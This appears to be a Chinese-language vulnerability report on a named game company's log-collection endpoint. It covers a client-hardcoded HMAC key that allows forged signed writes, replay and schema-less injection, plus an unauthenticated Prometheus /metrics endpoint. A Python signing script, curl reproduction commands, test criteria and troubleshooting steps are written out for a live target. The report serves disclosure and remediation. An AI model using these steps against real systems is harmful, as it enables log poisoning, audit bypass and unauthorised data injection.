# gamelog 日志采集端点未授权写入（硬编码 HMAC 密钥）+ /metrics 未授权

## 0. 资产与结论

- 入口：`https://gamelog.aigame123.com/api/v1/log_collect`（POST）
- 同类只读面：`https://gamelog.aigame123.com/metrics`（GET，无鉴权）
- 结论：该端点**唯一的鉴权**是客户端内硬编码的 HMAC-SHA256 密钥。任何拿到客户端安装包/bundle 的人都能算出合法签名，向生产日志管道写入任意伪造条目；服务端不校验 `X-App-Id`、无防重放、对 body 无 schema 校验。`/metrics` 零凭据暴露生产指标。

---

## 1. 前置条件

1. 能拿到目标客户端（APK / RN bundle / H5 JS 任一）。本例为 RN/JS 型分发，签名实现位于 `main_index.dec.js` 的 `ReportManager` 类中（字符串 `_spinAppSecret` / `_spinAppId` 附近，本例偏移约 3277981）。
2. 从中提取：
   - `_spinAppSecret`：通常是 **keyId → secret 的映射**（多环境共用一份代码，keyId=2/3 分别是不同环境的 secret），生产用哪一个必须逐个实测。
   - `_spinAppId`：如 `aigame-slots-india`（注意该值服务端**不校验**）。
3. 服务端签名算法（由 `ReportManager._generateSignature` 反出，标准实现，无魔改）：

   ```
   X-Signature = hex( HMAC-SHA256( secret, str(timestamp_ms) + "." + body ) )
   ```

   `body` 是**实际发出的原始字节**。
4. 不需要任何 Cookie / 会话 / 账号。Cloudflare 前置可直接访问。

> 密钥值在本条目中刻意脱敏为 `<REDACTED>`，复现时按上述位置从客户端提取，不要跨目标猜测。

---

## 2. 构造请求（最小可复现）

```python
import hmac, hashlib, time, json

SECRET = "<REDACTED>"      # = ReportManager._spinAppSecret[<prodKeyId>]
APP_ID = "<_spinAppId>"

body_obj = {
  "uid": "",
  "client_time": "2026-11-05T00:22:31.000Z",
  "module_section": [{
    "app_id": APP_ID, "event": "artex_probe", "uid": "",
    "device_id": "artex36213", "timestamp": "1793838151425",
    "platform": "android", "version": "1.0.0",
    "marketCode": "IN", "timeZone": "Asia/Kolkata",
    "currencyCode": "INR", "bossId": "artex"
  }]
}
body = json.dumps(body_obj, separators=(",", ":"), ensure_ascii=False)
ts   = str(int(time.time() * 1000))
sig  = hmac.new(SECRET.encode(), f"{ts}.{body}".encode(), hashlib.sha256).hexdigest()
print(ts, sig)
# 发送时务必用 --data-binary 原样发出 body，不要重新序列化
```

```bash
curl -k -s --noproxy "*" --resolve gamelog.aigame123.com:443:<真实A记录> \
  -H "content-type: application/json" \
  -H "X-App-Id: <_spinAppId>" \
  -H "X-Timestamp: <ts>" \
  -H "X-Signature: <sig>" \
  --data-binary '<上面打印的 body 逐字节原文>' \
  https://gamelog.aigame123.com/api/v1/log_collect
```

期望回显：

```
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 30

{"code":0,"message":"success"}
```

---

## 3. 判据（必须做阴性对照，否则无法区分"密钥可伪造"与"根本无鉴权"）

| # | 操作 | 期望 | 说明 |
|---|------|------|------|
| a | 正确签名发包 | `200 {"code":0,"message":"success"}` | 生产采集端真实受理 |
| b | 签名改 64 个 `0`，或删除 `X-Signature` | `401 {"code":401,"message":"Unauthorized"}` | **证明签名确实被校验**，a 的 200 来自正确密钥 |
| c | `X-App-Id` 改为任意伪造值（签名不变） | `200 {"code":0,...}` | App-Id 不参与校验 |
| d | 同一 `ts` + `sig` + `body` 原样重放第二次 | 两次都 `200` | **无防重放** |
| e | `ts` 回退 2 小时后再签名 | `401` | 存在时间窗，重放需在窗口内 |
| f | body 传 `[]` / `uid` 传对象 / `module_section` 传字符串 / `uid=1e309` / `uid` 含 `\u0000` | 全部 `200 success` | **服务端无 schema 校验** |

只有 a 与 b 同时成立，才能判定为"客户端硬编码密钥导致的未授权写入"；若 b 也返回 200，则是完全无鉴权（定性要改）。

---

## 4. /metrics 未授权

```bash
curl -k -s --noproxy "*" --resolve gamelog.aigame123.com:443:<真实A记录> \
  https://gamelog.aigame123.com/metrics
```

实测回显（无任何凭据）：

```
HTTP/1.1 200 OK
Content-Type: text/plain; version=0.0.4

slots_spin_collect_sender_forward_success_total 28729231
slots_spin_collect_ingress_request_duration_seconds_count 28744445
slots_spin_collect_downstream_responses_total{status="200"} 28729231
...
```

判据：状态 200 且响应体是 Prometheus 文本格式（`text/plain; version=0.0.4`），指标名带 `*_collect_*` / `sender_forward_*` / `downstream_responses_total` 前缀，即可确认与 log_collect 同属一套日志管道。这些累计值直接给出请求规模、下游转发成功率与下游状态码分布。

---

## 5. 失败时的常见原因（按命中率排序）

1. **body 被重新序列化**：`requests`/`curl -d`/再次 `json.dumps` 会改变键序、空格或转义，导致签名原文与实际发送字节不一致 → 401。必须保留第一次序列化出来的字符串，用 `--data-binary` 原样发。
2. **签名原文顺序或分隔符写错**：是 `ts + "." + body`（毫秒时间戳在前，点号分隔），不是 `body + ts`，不是 `&`。
3. **用错 keyId 的 secret**：`_spinAppSecret` 是多环境映射，逐个试；用测试环境的 secret 打生产 → 401。
4. **时间戳单位错**：必须毫秒；秒级 → 401（或超出窗口）。
5. **网络层**：本机 DNS 若被 fake-IP 劫持或走了系统代理，会得到 526/超时；用 `--noproxy "*"` + `--resolve` 到真实 A 记录（必要时先 DoH 查 A）。
6. **同族环境差异**：同密钥体系的 staging/测试端点对 schema 有校验（返回 `400 missingFields ...`），比生产严；不要用 staging 的行为否定生产结论，也不要反过来。

---

## 6. 影响与边界

- 影响：日志管道投毒 / 审计绕过 / 伪造业务事件 / 运营数据污染；`/metrics` 泄露服务规模与下游健康度，可用于评估打击面。
- 未发现：命令执行、文件读写、数据库凭据、管理后台入口。
- 定性为 medium：写入面真实存在且可无限重放，但落点是日志而非业务状态。

---

## 7. 证据留档（本次实测）

- 时间：2026-11-05 00:22~00:35
- 工具：Windows `curl.exe`，`-k --noproxy "*" --resolve gamelog.aigame123.com:443:104.21.94.60`
- 签名：`python313 hmac`，secret 取自客户端 bundle 的 `ReportManager._spinAppSecret`
- 原始响应：`resp_p1_0.bin`（200 success）、`resp_w1.bin`（401 对照）、`metrics_gamelog.txt`（8316B）